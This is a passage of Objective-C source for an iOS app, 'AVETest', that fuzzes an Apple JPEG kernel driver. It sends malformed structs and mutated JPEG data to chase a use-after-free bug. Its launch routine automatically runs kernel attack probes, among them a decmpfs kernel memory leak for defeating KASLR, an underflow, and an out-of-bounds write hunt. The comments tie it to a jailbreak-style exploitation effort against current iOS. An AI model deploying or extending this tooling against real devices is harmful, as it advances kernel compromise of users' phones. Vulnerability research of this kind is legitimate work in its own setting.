            in.asyncToken = 0xB100 + i; // async - sync decode hangs driver
            char tag[32]; snprintf(tag, sizeof(tag), "size-%#zx", szs[i]);
            AJPEGStruct out = {0}; size_t osz = sizeof(out);
            printf("[i] 43816: %s in=%#zx\n", tag, szs[i]); fflush(stdout);
            kern_return_t kr = jfz_call(c, 1, &in, szs[i], &out, &osz);
            printf("[i] 43816: %s kr=%#x\n", tag, kr); fflush(stdout);
        }
    }

    // baseline sync decode sanity
    jfz_case(c, 1, &base, "baseline-sync");

    // Phase B: single-field extremes (async token set -> non-blocking submit,
    // still exercises parse/queue paths; panic anywhere = hit)
    static const uint32_t EV[] = {0, 1, 2, 0x10, 0x100, 0x1000,
                                  0x7fffffff, 0x80000000, 0xfffffffe, 0xffffffff};
    // offsets verified vs packed AJPEGStruct (0x58 bytes)
    struct { const char *name; size_t off; } fields[] = {
        {"field_04",  4}, {"field_0C", 12}, {"field_10", 16},
        {"field_1C", 28}, {"width",    20}, {"height",   24},
        {"xOffset",  36}, {"yOffset",  40}, {"subsampling",44},
        {"flags",    32}, {"codecID",  72}, {"outWidth",76},
        {"outHeight",80}, {"field_54", 84},
    };
    char tag[64];
    for (unsigned f = 0; f < sizeof(fields)/sizeof(fields[0]); f++) {
        for (unsigned v = 0; v < sizeof(EV)/sizeof(EV[0]); v++) {
            AJPEGStruct in = base;
            // mostly SYNC now: async submits flooded codec queue (~1500 jobs)
            // -> system lag + wedged camera. 1-in-4 stays async for coverage.
            in.asyncToken = (v & 3) ? 0 : (0xB000 + f * 0x100 + v);
            *(uint32_t *)((char *)&in + fields[f].off) = EV[v];
            snprintf(tag, sizeof(tag), "fld-%s=%#x", fields[f].name, EV[v]);
            jfz_case(c, 1, &in, tag);
        }
    }
    // asyncToken / asyncToken2 / field_40 64-bit extremes
    static const uint64_t EV64[] = {0, 1, 0xffffffffffffffffULL,
                                    0x8000000000000000ULL, 0x4141414141414141ULL};
    for (unsigned v = 0; v < sizeof(EV64)/sizeof(EV64[0]); v++) {
        AJPEGStruct in = base;
        in.asyncToken = EV64[v];
        snprintf(tag, sizeof(tag), "tok=%#llx", (unsigned long long)EV64[v]);
        jfz_case(c, 1, &in, tag);
    }
    for (unsigned v = 0; v < sizeof(EV64)/sizeof(EV64[0]); v++) {
        AJPEGStruct in = base;
        in.asyncToken2 = EV64[v];
        snprintf(tag, sizeof(tag), "tok2=%#llx", (unsigned long long)EV64[v]);
        jfz_case(c, 1, &in, tag);
    }
    for (unsigned v = 0; v < sizeof(EV64)/sizeof(EV64[0]); v++) {
        AJPEGStruct in = base;
        in.field_40 = EV64[v];
        snprintf(tag, sizeof(tag), "f40=%#llx", (unsigned long long)EV64[v]);
        jfz_case(c, 1, &in, tag);
    }
    // invalid surface IDs
    for (unsigned v = 0; v < 4; v++) {
        uint32_t bad[] = {0, 1, 0xffffffff, sID + 0x10000};
        AJPEGStruct in = base;
        in.sourceID = bad[v]; in.asyncToken = 0xC000 + v;
        snprintf(tag, sizeof(tag), "badsrc=%#x", bad[v]);
        jfz_case(c, 1, &in, tag);
        in = base; in.destID = bad[v]; in.asyncToken = 0xD000 + v;
        snprintf(tag, sizeof(tag), "baddst=%#x", bad[v]);
        jfz_case(c, 1, &in, tag);
    }

    // Phase C: sync decode with plausible-but-wrong combos (decode actually runs)
    // dst formats
    static const uint32_t FMTS[] = {0x42475241, 0x41524742, 0x7230316c,
                                    0x34323076, 0x3031386c, 0x58524742};
    for (unsigned i = 0; i < sizeof(FMTS)/sizeof(FMTS[0]); i++) {
        IOSurfaceRef ds = jfz_dst_fmt(FW, FH, FMTS[i], 4);
        if (!ds) { printf("[i] 43816: fmt %#x create failed\n", FMTS[i]); continue; }
        AJPEGStruct in;
        jpeg_fill(&in, sID, IOSurfaceGetID(ds), FW, FH, 0, 0, 0);
        snprintf(tag, sizeof(tag), "sync-fmt-%#x", FMTS[i]);
        jfz_case(c, 1, &in, tag);
        CFRelease(ds);
    }
    // declared dims vs real surface mismatches (sync, capped to stay fast)
    static const uint32_t DIMV[] = {32, 64, 128, 512, 1024, 2048, 4096, 0};
    for (unsigned i = 0; i < sizeof(DIMV)/sizeof(DIMV[0]); i++) {
        AJPEGStruct in;
        jpeg_fill(&in, sID, dID, DIMV[i], DIMV[i], 0, 0, 0);
        snprintf(tag, sizeof(tag), "sync-dim-%u", DIMV[i]);
        jfz_case(c, 1, &in, tag);
        // declared small, out large
        jpeg_fill(&in, sID, dID, FW, FH, 0, 0, 0);
        in.outWidth = DIMV[i]; in.outHeight = DIMV[i];
        snprintf(tag, sizeof(tag), "sync-outdim-%u", DIMV[i]);
        jfz_case(c, 1, &in, tag);
    }
    // buffer-size fields plausible mismatches (sync)
    {
        uint32_t bs[] = {0, 1, 0x100, FW*FH, FW*FH*4, FW*FH*2,
                         0x7fffffff, 0xffffffff};
        for (unsigned i = 0; i < sizeof(bs)/sizeof(bs[0]); i++) {
            AJPEGStruct in = base;
            in.field_04 = bs[i];
            snprintf(tag, sizeof(tag), "sync-f04-%#x", bs[i]);
            jfz_case(c, 1, &in, tag);
            in = base; in.field_0C = bs[i];
            snprintf(tag, sizeof(tag), "sync-f0c-%#x", bs[i]);
            jfz_case(c, 1, &in, tag);
            in = base; in.field_10 = bs[i];
            snprintf(tag, sizeof(tag), "sync-f10-%#x", bs[i]);
            jfz_case(c, 1, &in, tag);
        }
    }
    // codecID sweep sync
    for (uint32_t cd = 0; cd <= 8; cd++) {
        AJPEGStruct in = base; in.codecID = cd;
        snprintf(tag, sizeof(tag), "sync-cd-%u", cd);
        jfz_case(c, 1, &in, tag);
    }
    // subsampling / offsets / flags sync combos
    for (uint32_t sub = 0; sub <= 8; sub++) {
        AJPEGStruct in = base; in.subsampling = sub;
        snprintf(tag, sizeof(tag), "sync-sub-%u", sub);
        jfz_case(c, 1, &in, tag);
    }
    for (uint32_t fl = 0; fl <= 0xff; fl += 0x55) {
        AJPEGStruct in = base; in.flags = fl;
        snprintf(tag, sizeof(tag), "sync-fl-%#x", fl);
        jfz_case(c, 1, &in, tag);
    }
    {
        uint32_t offs[] = {1, 16, FW/2, FW-1, FW, FW+1, 0x7fffffff, 0xffffffff};
        for (unsigned i = 0; i < sizeof(offs)/sizeof(offs[0]); i++) {
            AJPEGStruct in = base;
            in.xOffset = offs[i]; in.yOffset = offs[i];
            snprintf(tag, sizeof(tag), "sync-off-%#x", offs[i]);
            jfz_case(c, 1, &in, tag);
        }
    }

    // Phase D: malformed JPEG payloads — mutate src surface bytes
    {
        size_t jlen = fjpeg.length;
        NSMutableData *mut = [fjpeg mutableCopy];
        uint8_t *jb = (uint8_t *)mut.mutableBytes;
        unsigned hits = 0;
        for (unsigned it = 0; it < 300 && !g_jpeg_stop; it++) {
            // random mutations
            unsigned nmut = 1 + (arc4random() % 8);
            for (unsigned m = 0; m < nmut; m++)
                jb[arc4random() % jlen] = arc4random() & 0xff;
            if (it % 3 == 0) jb[arc4random() % jlen] ^= 0xff;
            // occasionally truncate semantics: scribble tail
            if (it % 7 == 0 && jlen > 64)
                memset(jb + jlen - 64, arc4random() & 0xff, 64);
            IOSurfaceLock(fsrc, 0, NULL);
            memcpy(IOSurfaceGetBaseAddress(fsrc), jb, jlen);
            IOSurfaceUnlock(fsrc, 0, NULL);
            AJPEGStruct in = base;
            in.asyncToken = (it % 4 == 0) ? (0xE000 + it) : 0; // 1-in-4 async
            snprintf(tag, sizeof(tag), "jpegmut-%u", it);
            jfz_case(c, 1, &in, tag);
            hits++;
            if (it % 50 == 49) { // restore pristine jpeg
                IOSurfaceLock(fsrc, 0, NULL);
                memcpy(IOSurfaceGetBaseAddress(fsrc), fjpeg.bytes, jlen);
                IOSurfaceUnlock(fsrc, 0, NULL);
            }
        }
        // restore
        IOSurfaceLock(fsrc, 0, NULL);
        memcpy(IOSurfaceGetBaseAddress(fsrc), fjpeg.bytes, jlen);
        IOSurfaceUnlock(fsrc, 0, NULL);
        printf("[i] 43816: jpegmut done %u iters\n", hits);
    }

    // Phase E: churn — parallel conns, random params, tight open/close
    printf("[i] 43816: churn start\n");
    g_jpeg_stop = 0;
    dispatch_group_t cg = dispatch_group_create();
    for (int t = 0; t < 3; t++) {
        dispatch_group_async(cg, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            char ctag[64];
            for (int it = 0; it < 150 && !g_jpeg_stop; it++) {
                io_connect_t tc = 0;
                if (IOServiceOpen(svc, mach_task_self(), 0, &tc) != KERN_SUCCESS || !tc)
                    break;
                AJPEGStruct in = base;
                in.asyncToken = (it % 8 == 0) ? (0xF000 + it) : 0; // rare async
                in.codecID = arc4random() % 6;
                in.subsampling = arc4random() % 6;
                in.flags = arc4random() & 0xff;
                in.field_04 = arc4random();
                in.field_0C = arc4random();
                in.field_10 = arc4random();
                in.xOffset = arc4random() % (FW * 2);
                in.yOffset = arc4random() % (FH * 2);
                in.outWidth = arc4random() % (FW * 4);
                in.outHeight = arc4random() % (FH * 4);
                snprintf(ctag, sizeof(ctag), "churn-t%d-i%d", t, it);
                jfz_case(tc, 1, &in, ctag);
                if ((it & 3) == 0) IOServiceClose(tc);
                else { /* keep some open briefly */ usleep(2000); IOServiceClose(tc); }
            }
        });
    }
    dispatch_group_wait(cg, dispatch_time(DISPATCH_TIME_NOW, 120 * NSEC_PER_SEC));
    g_jpeg_stop = 1;

    IOServiceClose(c);
    CFRelease(fsrc); CFRelease(fdst);
    IOObjectRelease(svc);
    printf("[i] 43816: fuzz done\n");
}
@interface RootVC : UIViewController
- (void)copyLog;
- (UIButton *)roundedButton:(NSString *)t color:(UIColor *)c frame:(CGRect)f;
@end

@implementation RootVC
- (UIButton *)roundedButton:(NSString *)t color:(UIColor *)c frame:(CGRect)f
{
    UIButton *b = [UIButton buttonWithType:UIButtonTypeSystem];
    [b setTitle:t forState:UIControlStateNormal];
    b.titleLabel.font = [UIFont boldSystemFontOfSize:15];
    [b setTitleColor:UIColor.whiteColor forState:UIControlStateNormal];
    b.backgroundColor = c;
    b.layer.cornerRadius = 12;
    b.clipsToBounds = YES;
    b.frame = f;
    return b;
}

- (void)viewDidLoad
{
    [super viewDidLoad];
    // Dopamine-style dark background
    self.view.backgroundColor = [UIColor colorWithRed:0.10 green:0.10 blue:0.11 alpha:1];

    UILabel *title = [[UILabel alloc] initWithFrame:
        CGRectMake(0, 54, self.view.bounds.size.width, 40)];
    title.text = @"AVETest";
    title.font = [UIFont boldSystemFontOfSize:32];
    title.textColor = UIColor.whiteColor;
    title.textAlignment = NSTextAlignmentCenter;
    title.autoresizingMask = UIViewAutoresizingFlexibleWidth;
    [self.view addSubview:title];

    CGFloat bw = (self.view.bounds.size.width - 56) / 2;
    UIButton *run = [self roundedButton:@"RUN SWEEP"
                                  color:[UIColor colorWithRed:0.04 green:0.52 blue:1.0 alpha:1]
                                  frame:CGRectMake(20, 106, bw, 48)];
    [run addTarget:self action:@selector(runIPv6) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:run];

    UIButton *copy = [self roundedButton:@"COPY LOG"
                                   color:[UIColor colorWithRed:0.17 green:0.17 blue:0.18 alpha:1]
                                   frame:CGRectMake(36 + bw, 106, bw, 48)];
    [copy addTarget:self action:@selector(copyLog) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:copy];

    UILabel *st = [[UILabel alloc] initWithFrame:
        CGRectMake(0, 162, self.view.bounds.size.width, 20)];
    st.text = @"iOS 18.7.8 · A12 · kernel probe";
    st.font = [UIFont systemFontOfSize:12];
    st.textColor = [UIColor colorWithWhite:0.55 alpha:1];
    st.textAlignment = NSTextAlignmentCenter;
    st.autoresizingMask = UIViewAutoresizingFlexibleWidth;
    [self.view addSubview:st];

    // log card
    CGFloat cardY = 190;
    UIView *card = [[UIView alloc] initWithFrame:
        CGRectMake(12, cardY, self.view.bounds.size.width - 24,
                   self.view.bounds.size.height - cardY - 12)];
    card.backgroundColor = [UIColor colorWithRed:0.15 green:0.15 blue:0.16 alpha:1];
    card.layer.cornerRadius = 14;
    card.clipsToBounds = YES;
    card.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
    [self.view addSubview:card];

    gLogView = [[UITextView alloc] initWithFrame:CGRectInset(card.bounds, 8, 8)];
    gLogView.editable = NO;
    gLogView.backgroundColor = UIColor.clearColor;
    gLogView.textColor = [UIColor colorWithRed:0.92 green:0.92 blue:0.95 alpha:1];
    gLogView.font = [UIFont monospacedSystemFontOfSize:10 weight:UIFontWeightRegular];
    gLogView.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
    [card addSubview:gLogView];
}

- (void)copyLog
{
    NSString *txt = gLogBuf.length ? gLogBuf : (gLogView.text ?: @"");
    [UIPasteboard generalPasteboard].string = txt;
    printf("[i] UI: log copied to pasteboard (%lu chars)\n",
           (unsigned long)txt.length);
}

- (void)runIPv6
{
    oursword_install_crash_handlers();
    [UIApplication sharedApplication].idleTimerDisabled = YES;
    printf("[i] AVETest: slim sweep starting\n");
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        oursword_open_log();
        // sweep: live leads first. jpeg_uaf removed - CVE-2026-20687 fixed in 18.7.7.
        // ds_probe removed from auto-run - map_and_slide EINVAL dead end.
        svc_open_census();        // map reachable kernel attack surface first
        decmpfs_leak();           // 113910 LZBITMAP kernel mem disclosure (KASLR!)
        decmpfs_abyss();          // decmpfs bytes_read underflow -> uninit kernel pages
        decmpfs_rsrc_fuzz();      // ResourceFork end_offset table -> OOB write hunt
        ane_recon();               // ANE DirectPath selmap - 28928/43748/84494/112696 live
        jpeg_fuzz43816();          // 43816 JPEG UAF - LAST: sync cases can hang driver
        // trimmed: ipv6_recon (28972 needs root), cmsg/groom/mcast already clean
        printf("[i] AVETest: slim sweep finished\n");
    });
}
@end

@interface AppDelegate : UIResponder <UIApplicationDelegate>
@property(nonatomic, strong) UIWindow *window;
@end

@implementation AppDelegate
- (BOOL)application:(UIApplication *)application didFinishLaunchingWithOptions:(NSDictionary *)launchOptions
{
    oursword_open_log();
    self.window = [[UIWindow alloc] initWithFrame:[UIScreen mainScreen].bounds];
    self.window.rootViewController = [RootVC new];
    [self.window makeKeyAndVisible];
    printf("[i] AVETest: shell up, auto-starting slim sweep in 2s\n");
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, 2 * NSEC_PER_SEC),
                   dispatch_get_main_queue(), ^{
        [(RootVC *)self.window.rootViewController runIPv6];
    });
    return YES;
}
@end

int main(int argc, char *argv[])
{
    @autoreleasepool {
        return UIApplicationMain(argc, argv, nil,
                                 NSStringFromClass([AppDelegate class]));
    }
}
